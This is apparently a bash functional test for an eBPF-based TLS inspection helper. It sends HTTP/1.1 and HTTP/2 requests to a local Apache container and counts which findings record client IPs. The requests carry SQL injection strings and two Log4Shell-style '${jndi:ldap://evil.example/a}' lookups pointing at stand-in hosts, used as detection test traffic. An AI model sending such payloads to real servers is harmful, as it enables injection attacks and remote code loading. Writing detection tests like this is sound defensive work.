#!/bin/bash
# Apache functional/IP test (inside WSL): tls-apache.sh <image> [extra docker env for the helper, e.g. -e TYROSD_TLS_FORCE_SYSCALL=1]
# 12 attacks (HTTP/1.1, HTTP/2, keep-alive, with and without X-Forwarded-For); prints how many findings carry a client IP.
IMG=$1; HENV=${2:-}
PROF=${PROF:-release}
NAME=tn-apf
docker rm -f $NAME tlsh >/dev/null 2>&1
docker network inspect tls-net >/dev/null 2>&1 || docker network create tls-net >/dev/null
docker run -d --name $NAME --network tls-net --network-alias web $IMG >/dev/null
sleep 3
docker run -d --name tlsh --privileged --pid=host $HENV -v /sys/kernel/btf:/sys/kernel/btf:ro -v tyrosd-tlsa-target:/t:ro ebpf-spike-dev \
  /t/$PROF/tyrosecd tls helper --secs 30 --batch-ms 20 >/dev/null
sleep 4
docker run --rm --network tls-net spike-client bash -c '
  U=https://web
  for i in 1 2 3; do curl -sk --http1.1 -X POST -d "q=1 union select 1,2,3-- -&n=$i" $U/post -o /dev/null; done
  curl -sk --http1.1 -X POST -d "q=2 union select 1,2" $U/post $U/post -o /dev/null -o /dev/null
  curl -sk --http1.1 -H "X-Forwarded-For: 203.0.113.9" -X POST -d "q=3 union select 4,5" $U/post -o /dev/null
  curl -sk --http1.1 -H "X-Api-Version: \${jndi:ldap://evil.example/a}" $U/h -o /dev/null
  curl -sk --http2 -X POST -d "q=4 union select 6,7" $U/h2post -o /dev/null
  curl -sk --http2 -H "X-Forwarded-For: 203.0.113.10" -H "X-Test: \${jndi:ldap://h2.example/x}" $U/h2h -o /dev/null
  for i in 1 2 3 4 5 6; do curl -sk --http1.1 -X POST -d "q=5 union select $i,2" $U/post -o /dev/null; done
  echo clients-done
' 2>&1 | tail -1
sleep 3
docker stop -t 12 tlsh >/dev/null 2>&1
LOG=$(docker logs tlsh 2>&1)
echo "$LOG" | grep -c '"t":"finding"' | sed 's/^/findings: /'
echo "$LOG" | grep '"t":"finding"' | grep -o '"ip":"[^"]*"' | sort | uniq -c
echo "$LOG" | grep '"t":"attach"\|"t":"scan"' | cut -c1-500 | head -3
echo "$LOG" | grep '"t":"stats"' | tail -1 | grep -o '"fd_hit":[0-9]*\|"fd_miss":[0-9]*\|"apr_ok":[0-9]*\|"apr_bad":[0-9]*\|"syscall_fallback":[a-z]*\|"tls_events":[0-9]*\|"tls_dropped_events":[0-9]*' | tr '\n' ' '; echo
echo "$LOG" | grep "\"t\":\"stats\"" | tail -1 | cut -c1-1500
echo "exit: $(docker inspect tlsh --format '{{.State.ExitCode}}')"
docker rm -f $NAME tlsh >/dev/null 2>&1
